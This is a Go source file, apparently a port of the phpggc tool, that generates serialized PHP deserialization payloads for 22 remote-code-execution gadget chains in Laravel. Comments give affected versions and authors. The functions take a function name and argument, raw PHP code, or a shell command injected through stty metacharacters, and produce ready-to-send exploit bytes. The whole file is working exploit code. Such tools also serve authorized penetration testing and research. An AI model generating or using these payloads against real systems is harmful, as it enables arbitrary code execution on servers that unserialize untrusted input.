package php

// This file ports the gadget chains in phpggc/gadgetchains/Laravel/RCE.
// Each function returns bytes byte-identical to phpggc's CLI output for
// the same chain id and parameters. Affected version ranges and gadget
// vectors are documented per-chain; see README.md for the catalog.

// laravelPendingBroadcast wraps a gadget object as the $events property
// of PendingBroadcast. Vector for most Laravel
// chains is the PendingBroadcast::__destruct -> dispatch flow.
// includeEventProp toggles the second $event property (some chains
// declare it, others rely on a single-property PendingBroadcast).
func laravelPendingBroadcast(events Node, event Node, includeEventProp bool) Node {
	if includeEventProp {
		return Object(
			phpClass("Laravel.PendingBroadcast"),
			Prot(phpProp("events"), events),
			Prot(phpProp("event"), event),
		)
	}

	return Object(
		phpClass("Laravel.PendingBroadcast"),
		Prot(phpProp("events"), events),
	)
}

// LaravelRCE1 builds the Laravel 5.4.27 chain by cfreal:
// PendingBroadcast -> Faker Generator whose $formatters["dispatch"] is
// the function name. Vector: __destruct.
func LaravelRCE1(function, parameter string) []byte {
	events := Object(
		phpClass("Faker.Generator"),
		Prot(phpProp("formatters"), ArrayOf(Entry(Str(phpFunc("dispatch")), Str(function)))),
	)

	return Dump(laravelPendingBroadcast(events, Str(parameter), true))
}

// LaravelRCE2 builds the Laravel 5.4.0-8.6.9+ chain by cfreal:
// PendingBroadcast -> Events Dispatcher whose listeners[parameter]
// is [function]. Vector: __destruct.
func LaravelRCE2(function, parameter string) []byte {
	events := Object(
		phpClass("Laravel.EventsDispatcher"),
		Prot(phpProp("listeners"), ArrayOf(
			Entry(Str(parameter), ArrayOf(Entry(Int(0), Str(function)))),
		)),
	)

	return Dump(laravelPendingBroadcast(events, Str(parameter), true))
}

// LaravelRCE3 builds the Laravel 5.5.0-5.8.35 chain by cfreal:
// PendingBroadcast -> ChannelManager with customCreators[x] = function.
// Vector: __destruct.
func LaravelRCE3(function, parameter string) []byte {
	events := Object(
		phpClass("Laravel.ChannelManager"),
		Prot(phpProp("app"), Str(parameter)),
		Prot(phpProp("defaultChannel"), Str(phpLiteral("x"))),
		Prot(phpProp("customCreators"), ArrayOf(Entry(Str(phpLiteral("x")), Str(function)))),
	)

	return Dump(laravelPendingBroadcast(events, Null(), false))
}

// LaravelRCE4 builds the Laravel 5.4.0-8.6.9+ chain by cfreal:
// PendingBroadcast -> Validation Validator whose public
// $extensions[""] = function. Vector: __destruct.
func LaravelRCE4(function, parameter string) []byte {
	events := Object(
		phpClass("Laravel.Validator"),
		Pub(phpProp("extensions"), ArrayOf(Entry(Str(phpLiteral("empty")), Str(function)))),
	)

	return Dump(laravelPendingBroadcast(events, Str(parameter), true))
}

// LaravelRCE5 builds the Laravel 5.8.30 PHPCode chain by cfreal:
// PendingBroadcast -> Bus Dispatcher with Mockery EvalLoader as the
// queue resolver, evaluating the code from a MockDefinition. Vector:
// __destruct. code is raw PHP wrapped in <?php ... ?> by phpggc.
func LaravelRCE5(code string) []byte {
	wrapped := renderTemplate("wrap_exit", code)
	events := Object(
		phpClass("Laravel.BusDispatcher"),
		Prot(phpProp("queueResolver"), ArrayOf(
			Entry(Int(0), Object(phpClass("Mockery.EvalLoader"))),
			Entry(Int(1), Str(phpFunc("load"))),
		)),
	)
	event := Object(
		phpClass("Laravel.BroadcastEvent"),
		Pub(phpProp("connection"), Object(
			phpClass("Mockery.MockDefinition"),
			Prot(phpProp("config"), Object(
				phpClass("Mockery.MockConfiguration"),
				Prot(phpProp("name"), Str(phpLiteral("abcdefg"))),
			)),
			Prot(phpProp("code"), Str(wrapped)),
		)),
	)

	return Dump(laravelPendingBroadcast(events, event, true))
}

// LaravelRCE6 builds the Laravel 5.5.*-5.8.35 PHPCode chain by ambionics:
// MessageBag::__toString -> sprintf -> PendingBroadcast (RCE/5 inner).
// Vector: __destruct via MessageBag $format. code is raw PHP.
func LaravelRCE6(code string) []byte {
	wrapped := renderTemplate("wrap_exit", code)
	inner := laravelPendingBroadcast(
		Object(
			phpClass("Laravel.BusDispatcher"),
			Prot(phpProp("queueResolver"), ArrayOf(
				Entry(Int(0), Object(phpClass("Mockery.EvalLoader"))),
				Entry(Int(1), Str(phpFunc("load"))),
			)),
		),
		Object(
			phpClass("Laravel.BroadcastEvent"),
			Pub(phpProp("connection"), Object(
				phpClass("Mockery.MockDefinition"),
				Prot(phpProp("config"), Object(
					phpClass("Mockery.MockConfiguration"),
					Prot(phpProp("name"), Str(phpLiteral("abcdefg"))),
				)),
				Prot(phpProp("code"), Str(wrapped)),
			)),
		),
		true,
	)

	return Dump(Object(
		phpClass("Laravel.MessageBag"),
		Prot(phpProp("messages"), ArrayOf()),
		Prot(phpProp("format"), inner),
	))
}

// LaravelRCE7 builds the Laravel <= 8.16.1 chain by ambionics:
// PendingBroadcast -> Bus Dispatcher with queueResolver="system" and
// CallQueuedClosure carrying the parameter. Vector: __destruct.
func LaravelRCE7(function, parameter string) []byte {
	events := Object(
		phpClass("Laravel.BusDispatcher"),
		Prot(phpProp("queueResolver"), Str(function)),
	)
	event := Object(
		phpClass("Laravel.CallQueuedClosure"),
		Prot(phpProp("connection"), Str(parameter)),
	)

	return Dump(laravelPendingBroadcast(events, event, true))
}

// LaravelRCE8 builds the Laravel 7.0.0-8.6.9+ chain by ambionics:
// GuzzleHttp FileCookieJar -> RequiredIf -> LazyOption whose
// callback is function and arguments[0] is parameter. Vector: __destruct
// fires writeCookies which __toString's the filename.
func LaravelRCE8(function, parameter string) []byte {
	lazy := Object(
		phpClass("PhpOption.LazyOption"),
		Priv(phpClass("PhpOption.LazyOption"), phpProp("callback"), Str(function)),
		Priv(phpClass("PhpOption.LazyOption"), phpProp("arguments"), ArrayOf(Entry(Int(0), Str(parameter)))),
	)
	requiredIf := Object(
		phpClass("Laravel.RequiredIf"),
		Pub(phpProp("condition"), ArrayOf(
			Entry(Int(0), lazy),
			Entry(Int(1), Str(phpFunc("get"))),
		)),
	)

	return Dump(Object(
		phpClass("Guzzle.FileCookieJar"),
		Priv(phpClass("Guzzle.FileCookieJar"), phpProp("filename"), requiredIf),
	))
}

// LaravelRCE9 builds the Laravel 5.4.0-9.1.8+ chain by Bee13oy:
// PendingBroadcast -> Bus Dispatcher with 5 properties (container,
// pipeline, pipes, handlers, queueResolver) and BroadcastEvent with
// public connection=parameter. Vector: __destruct.
func LaravelRCE9(function, parameter string) []byte {
	events := Object(
		phpClass("Laravel.BusDispatcher"),
		Prot(phpProp("container"), Null()),
		Prot(phpProp("pipeline"), Null()),
		Prot(phpProp("pipes"), ArrayOf()),
		Prot(phpProp("handlers"), ArrayOf()),
		Prot(phpProp("queueResolver"), Str(function)),
	)
	event := Object(
		phpClass("Laravel.BroadcastEvent"),
		Pub(phpProp("connection"), Str(parameter)),
	)

	return Dump(laravelPendingBroadcast(events, event, true))
}

// LaravelRCE10 builds the Laravel 5.6.0-9.1.8+ chain by Bee13oy:
// RequiredIf -> Auth RequestGuard with call_user_func('system', 'id').
// Vector: __toString (RequiredIf is castable to string at trigger).
func LaravelRCE10(function, parameter string) []byte {
	guard := Object(
		phpClass("Laravel.RequestGuard"),
		Pub(phpProp("callback"), Str(phpFunc("call_user_func"))),
		Pub(phpProp("request"), Str(function)),
		Pub(phpProp("provider"), Str(parameter)),
	)

	return Dump(Object(
		phpClass("Laravel.RequiredIf"),
		Pub(phpProp("condition"), ArrayOf(
			Entry(Int(0), guard),
			Entry(Int(1), Str(phpFunc("user"))),
		)),
	))
}

// LaravelRCE11 builds the Laravel 5.4.0-9.1.8+ chain by Bee13oy:
// Symfony Mime SMimePart with _headers["dispatch"]=function, inhann
// property carrying PendingBroadcast with public $event / $events (not
// the usual protected form, and reversed order) where the inner Faker
// Generator's $formatters is a binding-reference (R:2) back to the
// SMimePart's own $_headers. Vector: __destruct.
func LaravelRCE11(function, parameter string) []byte {
	inhann := Object(
		phpClass("Laravel.PendingBroadcast"),
		Pub(phpProp("event"), Str(parameter)),
		Pub(phpProp("events"), Object(
			phpClass("Faker.Generator"),
			Prot(phpProp("formatters"), RefBinding(2)),
		)),
	)

	return Dump(Object(
		phpClass("Symfony.MimeSMimePart"),
		Priv(phpClass("Symfony.MimeAbstractPart"), phpProp("headers"), Null()),
		Prot(phpProp("_headers"), ArrayOf(Entry(Str(phpFunc("dispatch")), Str(function)))),
		Pub(phpProp("inhann"), inhann),
	))
}

// LaravelRCE12 builds the Laravel 5.8.35 / 7.0.0 / 9.3.10 chain by
// Bee13oy: Monolog RollbarHandler -> RouteServiceProvider -> View
// Factory -> Symfony Console Application whose commandLoader is a
// Cache Repository whose store is a LazyOption that fires
// function(parameter). Vector: __destruct.
func LaravelRCE12(function, parameter string) []byte {
	lazy := Object(
		phpClass("PhpOption.LazyOption"),
		Priv(phpClass("PhpOption.LazyOption"), phpProp("option"), Null()),
		Priv(phpClass("PhpOption.LazyOption"), phpProp("callback"), Str(function)),
		Priv(phpClass("PhpOption.LazyOption"), phpProp("arguments"), ArrayOf(Entry(Int(0), Str(parameter)))),
	)
	cacheRepo := Object(
		phpClass("Laravel.CacheRepository"),
		Prot(phpProp("store"), lazy),
	)
	consoleApp := Object(
		phpClass("Symfony.ConsoleApplication"),
		Priv(phpClass("Symfony.ConsoleApplication"), phpProp("initialized"), Bool(true)),
		Priv(phpClass("Symfony.ConsoleApplication"), phpProp("commands"), ArrayOf(
			Entry(Int(0), Object(
				phpClass("Laravel.AliasLoader"),
				Prot(phpProp("aliases"), ArrayOf(Entry(Int(0), Str(phpProp("key"))))),
			)),
		)),
		Priv(phpClass("Symfony.ConsoleApplication"), phpProp("commandLoader"), cacheRepo),
	)
	viewFactory := Object(
		phpClass("Laravel.ViewFactory"),
		Prot(phpProp("finder"), consoleApp),
	)
	routeProvider := Object(
		phpClass("Laravel.RouteServiceProvider"),
		Prot(phpProp("app"), viewFactory),
	)

	return Dump(Object(
		phpClass("Monolog.RollbarHandler"),
		Priv(phpClass("Monolog.RollbarHandler"), phpProp("hasRecords"), Bool(true)),
		Prot(phpProp("rollbarLogger"), routeProvider),
	))
}

// LaravelRCE13 builds the Laravel 5.3.0-9.5.1+ chain by ambionics:
// PendingBroadcast -> DatabaseManager whose extensions[function]=
// "array_filter" and app[config][database.default]=function. Vector:
// __destruct.
func LaravelRCE13(function, parameter string) []byte {
	events := Object(
		phpClass("Laravel.DatabaseManager"),
		Prot(phpProp("app"), ArrayOf(Entry(Str(phpProp("config")), ArrayOf(
			Entry(Str(phpProp("database.default")), Str(function)),
			Entry(Str(phpProp("database.connections")), ArrayOf(
				Entry(Str(function), ArrayOf(Entry(Int(0), Str(parameter)))),
			)),
		)))),
		Prot(phpProp("extensions"), ArrayOf(Entry(Str(function), Str(phpFunc("array_filter"))))),
	)

	return Dump(laravelPendingBroadcast(events, Null(), false))
}

// LaravelRCE14 builds the Laravel 5.3.0-9.5.1+ chain by ambionics:
// PendingBroadcast -> Faker ValidGenerator with DefaultGenerator
// supplying parameter and validator=function. Vector: __destruct.
func LaravelRCE14(function, parameter string) []byte {
	events := Object(
		phpClass("Faker.ValidGenerator"),
		Prot(phpProp("generator"), Object(
			phpClass("Faker.DefaultGenerator"),
			Prot(phpProp("default"), Str(parameter)),
		)),
		Prot(phpProp("maxRetries"), Int(1)),
		Prot(phpProp("validator"), Str(function)),
	)

	return Dump(laravelPendingBroadcast(events, Null(), false))
}

// LaravelRCE15 builds the Laravel 5.5.0-v9.5.1+ chain by ambionics:
// PendingBroadcast -> QueueManager with connectors[func] = [
// RequestGuard, "user"]. The RequestGuard fires call_user_func via its
// protected $callback / $request / $provider. Vector: __destruct.
func LaravelRCE15(function, parameter string) []byte {
	guard := Object(
		phpClass("Laravel.RequestGuard"),
		Prot(phpProp("callback"), Str(phpFunc("call_user_func"))),
		Prot(phpProp("request"), Str(function)),
		Prot(phpProp("provider"), Str(parameter)),
	)
	events := Object(
		phpClass("Laravel.QueueManager"),
		Prot(phpProp("app"), ArrayOf(Entry(Str(phpProp("config")), ArrayOf(
			Entry(Str(phpProp("queue.default")), Str(phpProp("key"))),
			Entry(Str(phpProp("queue.connections.key")), ArrayOf(
				Entry(Str(phpProp("driver")), Str(phpProp("func"))),
			)),
		)))),
		Prot(phpProp("connectors"), ArrayOf(Entry(Str(phpProp("func")), ArrayOf(
			Entry(Int(0), guard),
			Entry(Int(1), Str(phpFunc("user"))),
		)))),
	)

	return Dump(laravelPendingBroadcast(events, Null(), false))
}

// LaravelRCE16 builds the Laravel 5.6.0-v9.5.1+ chain by Bee13oy:
// RotatingFileHandler -> RequiredIf -> RequestGuard.
// Vector: __destruct fires rotate() which __toString's the
// filenameFormat (RequiredIf) which fires the guard's callback.
func LaravelRCE16(function, parameter string) []byte {
	guard := Object(
		phpClass("Laravel.RequestGuard"),
		Prot(phpProp("callback"), Str(phpFunc("call_user_func"))),
		Prot(phpProp("request"), Str(function)),
		Prot(phpProp("provider"), Str(parameter)),
	)
	requiredIf := Object(
		phpClass("Laravel.RequiredIf"),
		Pub(phpProp("condition"), ArrayOf(
			Entry(Int(0), guard),
			Entry(Int(1), Str(phpFunc("user"))),
		)),
	)

	return Dump(Object(
		phpClass("Monolog.RotatingFileHandler"),
		Prot(phpProp("mustRotate"), Bool(true)),
		Prot(phpProp("filename"), Str(phpLiteral("anything"))),
		Prot(phpProp("filenameFormat"), requiredIf),
		Prot(phpProp("dateFormat"), Str(phpLiteral("l"))),
	))
}

// LaravelRCE17 builds the Laravel 10.31.0 chain by Lukas Maibaum + ssst0n3:
// PendingSingletonResourceRegistration -> DatabaseManager. The registrar's
// __destruct fires registerSingleton -> app[config][database.default].
// Vector: __destruct.
func LaravelRCE17(function, parameter string) []byte {
	db := Object(
		phpClass("Laravel.DatabaseManager"),
		Prot(phpProp("app"), ArrayOf(Entry(Str(phpProp("config")), ArrayOf(
			Entry(Str(phpProp("database.default")), Str(function)),
			Entry(Str(phpProp("database.connections")), ArrayOf(
				Entry(Str(function), Str(phpLiteral("a")+parameter)),
			)),
		)))),
		Prot(phpProp("factory"), Str(phpLiteral("anything"))),
		Prot(phpProp("extensions"), ArrayOf(Entry(Str(function), Str(phpFunc("array_filter"))))),
	)

	return Dump(Object(
		phpClass("Laravel.PendingSingletonResourceRegistration"),
		Prot(phpProp("registrar"), db),
		Prot(phpProp("name"), Str(phpProp("name"))),
		Prot(phpProp("controller"), Str(phpProp("controller"))),
		Prot(phpProp("options"), ArrayOf()),
	))
}

// LaravelRCE18 builds the Laravel 10.31.0 PHPCode chain by ssst0n3:
// GuzzleHttp FileCookieJar -> RequiredIf -> PHPUnit MockTrait whose
// classCode is the raw PHP. Vector: __destruct.
func LaravelRCE18(code string) []byte {
	mock := Object(
		phpClass("PHPUnit.MockTrait"),
		Priv(phpClass("PHPUnit.MockTrait"), phpProp("classCode"), Str(renderTemplate("code_exit_suffix", code))),
		Priv(phpClass("PHPUnit.MockTrait"), phpProp("mockName"), Str(phpLiteral("asd"))),
	)
	requiredIf := Object(
		phpClass("Laravel.RequiredIf"),
		Pub(phpProp("condition"), ArrayOf(
			Entry(Int(0), mock),
			Entry(Int(1), Str(phpFunc("generate"))),
		)),
	)

	return Dump(Object(
		phpClass("Guzzle.FileCookieJar"),
		Priv(phpClass("Guzzle.FileCookieJar"), phpProp("filename"), requiredIf),
	))
}

// LaravelRCE19 builds the Laravel 10.34 Command-injection chain by
// Synacktiv: Sleep with duration ->
// InvokableComponentVariable whose callable is a Prompts Terminal
// whose initialTtyMode injects the command via shell metacharacters
// in stty. Vector: __destruct. command is raw shell, wrapped in `;<cmd>;#`.
func LaravelRCE19(command string) []byte {
	terminal := Object(
		phpClass("Laravel.PromptsTerminal"),
		Pub(phpProp("initialTtyMode"), Str(renderTemplate("shell_command_guard", command))),
	)
	invokable := Object(
		phpClass("Laravel.InvokableComponentVariable"),
		Pub(phpProp("callable"), ArrayOf(
			Entry(Int(0), terminal),
			Entry(Int(1), Str(phpFunc("restoreTty"))),
		)),
	)

	return Dump(Object(
		phpClass("Laravel.Sleep"),
		Pub(phpProp("shouldSleep"), Bool(true)),
		Pub(phpProp("duration"), invokable),
	))
}

// LaravelRCE20 builds the Laravel 5.6-10.x chain by Synacktiv:
// PendingResourceRegistration -> ResourceRegistrar -> RequiredIf ->
// RequestGuard with parameter being 1 (integer for provider). Vector:
// __destruct fires __toString on $name which triggers RequiredIf.
func LaravelRCE20(function, parameter string) []byte {
	guard := Object(
		phpClass("Laravel.RequestGuard"),
		Prot(phpProp("callback"), Str(function)),
		Prot(phpProp("request"), Str(parameter)),
		Prot(phpProp("provider"), Int(1)),
	)
	requiredIf := Object(
		phpClass("Laravel.RequiredIf"),
		Pub(phpProp("condition"), ArrayOf(
			Entry(Int(0), guard),
			Entry(Int(1), Str(phpFunc("user"))),
		)),
	)

	return Dump(Object(
		phpClass("Laravel.PendingResourceRegistration"),
		Prot(phpProp("registrar"), Object(
			phpClass("Laravel.ResourceRegistrar"),
			Prot(phpProp("router"), Null()),
		)),
		Prot(phpProp("name"), requiredIf),
		Prot(phpProp("registered"), Bool(false)),
	))
}

// LaravelRCE21 builds the Laravel 5.1.* chain by Bee13oy:
// Swift_KeyCache_DiskKeyCache -> DefinedTargetClass
// -> Faker ValidGenerator -> DefaultGenerator. Vector: __destruct via
// disk cache flush -> ReflectionClass on DefinedTargetClass.
func LaravelRCE21(function, parameter string) []byte {
	validator := Object(
		phpClass("Faker.ValidGenerator"),
		Prot(phpProp("generator"), Object(
			phpClass("Faker.DefaultGenerator"),
			Prot(phpProp("default"), Str(parameter)),
		)),
		Prot(phpProp("validator"), Str(function)),
		Prot(phpProp("maxRetries"), Int(9)),
	)
	target := Object(
		phpClass("Mockery.DefinedTargetClass"),
		Priv(phpClass("Mockery.DefinedTargetClass"), phpProp("rfc"), validator),
	)

	return Dump(Object(
		phpClass("Swift.DiskKeyCache"),
		Priv(phpClass("Swift.DiskKeyCache"), phpProp("_keys"), ArrayOf(
			Entry(Str(phpLiteral("fallingskies")), ArrayOf(
				Entry(Str(phpLiteral("fallingskies")), Str(phpLiteral("fallingskies"))),
			)),
		)),
		Priv(phpClass("Swift.DiskKeyCache"), phpProp("_path"), target),
	))
}

// LaravelRCE22 builds the Laravel v10.0.0-v11.34.2+ chain by Synacktiv:
// PendingBroadcast -> CommonMark Environment with PrioritizedList of
// ListenerData whose listener is a ChainedBatchTruthTest with callback=
// function. Vector: __destruct fires dispatch -> league/event ->
// ChainedBatchTruthTest::__invoke -> call_user_func(callback, event).
func LaravelRCE22(function, parameter string) []byte {
	listener := Object(
		phpClass("Laravel.ChainedBatchTruthTest"),
		Prot(phpProp("callback"), Str(function)),
	)
	listenerData := Object(
		phpClass("League.ListenerData"),
		Priv(phpClass("League.ListenerData"), phpProp("event"), Str(phpClass("Laravel.ChannelLeadingSlash"))),
		Priv(phpClass("League.ListenerData"), phpProp("listener"), listener),
	)
	prio := Object(
		phpClass("League.PrioritizedList"),
		Priv(phpClass("League.PrioritizedList"), phpProp("list"), ArrayOf(
			Entry(Int(0), ArrayOf(Entry(Int(0), listenerData))),
		)),
	)
	env := Object(
		phpClass("League.Environment"),
		Priv(phpClass("League.Environment"), phpProp("extensionsInitialized"), Bool(true)),
		Priv(phpClass("League.Environment"), phpProp("listenerData"), prio),
	)
	event := Object(
		phpClass("Laravel.Channel"),
		Pub(phpProp("name"), Str(parameter)),
	)

	return Dump(laravelPendingBroadcast(env, event, true))
}
